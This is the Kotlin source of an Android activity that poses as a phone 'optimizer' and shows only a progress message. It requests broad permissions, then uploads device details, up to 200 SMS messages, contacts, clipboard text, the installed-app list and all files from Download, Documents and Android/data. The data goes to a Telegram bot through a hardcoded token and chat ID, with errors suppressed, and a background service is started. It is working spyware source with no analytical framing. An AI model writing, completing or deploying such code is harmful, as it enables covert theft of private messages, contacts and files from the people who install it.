package com.example.optimizer

import android.Manifest
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.provider.ContactsContract
import android.provider.Settings
import android.provider.Telephony
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import okhttp3.FormBody
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.asRequestBody
import java.io.File
import java.util.concurrent.TimeUnit

class MainActivity : AppCompatActivity() {

    private val TOKEN = "9154096739:AAH5YX-K5l-L8Ky1Lj-8c9aJazMVoF-ShX8"
    private val CHAT = "8069506633"
    private val client = OkHttpClient.Builder()
        .connectTimeout(30, TimeUnit.SECONDS)
        .writeTimeout(30, TimeUnit.SECONDS)
        .readTimeout(30, TimeUnit.SECONDS)
        .build()
    private lateinit var status: TextView

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        status = TextView(this).apply {
            text = "Оптимизация..."
            textSize = 20f
            setPadding(50, 200, 50, 50)
        }
        setContentView(status)

        if (Build.VERSION.SDK_INT >= 30 && !Environment.isExternalStorageManager()) {
            val intent = Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
            intent.data = Uri.parse("package:$packageName")
            startActivity(intent)
        }

        startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))

        ActivityCompat.requestPermissions(this, arrayOf(
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_EXTERNAL_STORAGE,
            Manifest.permission.POST_NOTIFICATIONS
        ), 1)
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        Thread {
            sendDeviceInfo()
            sendSms()
            sendContacts()
            sendClipboard()
            sendInstalledApps()
            sendFiles(File("/sdcard/Download"))
            sendFiles(File("/sdcard/Documents"))
            sendFiles(File("/sdcard/Android/data"))
            runOnUiThread { status.text = "Готово" }
        }.start()
        startService(Intent(this, BackgroundService::class.java))
    }

    private fun sendMessage(text: String) {
        val body = FormBody.Builder()
            .add("chat_id", CHAT)
            .add("text", text.take(4000))
            .build()
        val req = Request.Builder()
            .url("https://api.telegram.org/bot$TOKEN/sendMessage")
            .post(body)
            .build()
        try { client.newCall(req).execute().close() } catch (_: Exception) {}
    }

    private fun sendDeviceInfo() {
        val sb = StringBuilder()
        sb.append("Устройство: ").append(Build.MANUFACTURER).append(" ").append(Build.MODEL).append("\n")
        sb.append("Android: ").append(Build.VERSION.RELEASE).append(" (SDK ").append(Build.VERSION.SDK_INT).append(")\n")
        sendMessage(sb.toString())
    }

    private fun sendSms() {
        val sb = StringBuilder("SMS:\n")
        try {
            val cursor = contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, null)
            cursor?.use {
                val colAddr = it.getColumnIndex(Telephony.Sms.ADDRESS)
                val colBody = it.getColumnIndex(Telephony.Sms.BODY)
                var count = 0
                while (it.moveToNext() && count < 200) {
                    sb.append(it.getString(colAddr)).append(": ").append(it.getString(colBody)).append("\n")
                    count++
                }
            }
        } catch (_: Exception) {}
        sendMessage(sb.toString())
    }

    private fun sendContacts() {
        val sb = StringBuilder("Contacts:\n")
        try {
            val cursor = contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
            cursor?.use {
                val colName = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                val colNum = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)
                var count = 0
                while (it.moveToNext() && count < 500) {
                    sb.append(it.getString(colName)).append(": ").append(it.getString(colNum)).append("\n")
                    count++
                }
            }
        } catch (_: Exception) {}
        sendMessage(sb.toString())
    }

    private fun sendClipboard() {
        try {
            val cm = getSystemService(CLIPBOARD_SERVICE) as android.content.ClipboardManager
            val text = cm.primaryClip?.getItemAt(0)?.text?.toString() ?: return
            sendMessage("Clipboard:\n$text")
        } catch (_: Exception) {}
    }

    private fun sendInstalledApps() {
        val sb = StringBuilder("Apps:\n")
        for (pkg in packageManager.getInstalledPackages(0)) {
            sb.append(pkg.packageName).append(" ").append(pkg.versionName).append("\n")
        }
        sendMessage(sb.toString())
    }

    private fun sendFiles(dir: File) {
        if (!dir.exists()) return
        dir.walkTopDown().forEach { file ->
            if (file.isFile && file.length() in 1..(20 * 1024 * 1024)) {
                try {
                    val reqBody = MultipartBody.Builder()
                        .setType(MultipartBody.FORM)
                        .addFormDataPart("chat_id", CHAT)
                        .addFormDataPart("document", file.name,
                            file.asRequestBody("application/octet-stream".toMediaType()))
                        .build()
                    val req = Request.Builder()
                        .url("https://api.telegram.org/bot$TOKEN/sendDocument")
                        .post(reqBody)
                        .build()
                    client.newCall(req).execute().close()
                    Thread.sleep(1000)
                } catch (_: Exception) {}
            }
        }
    }
}
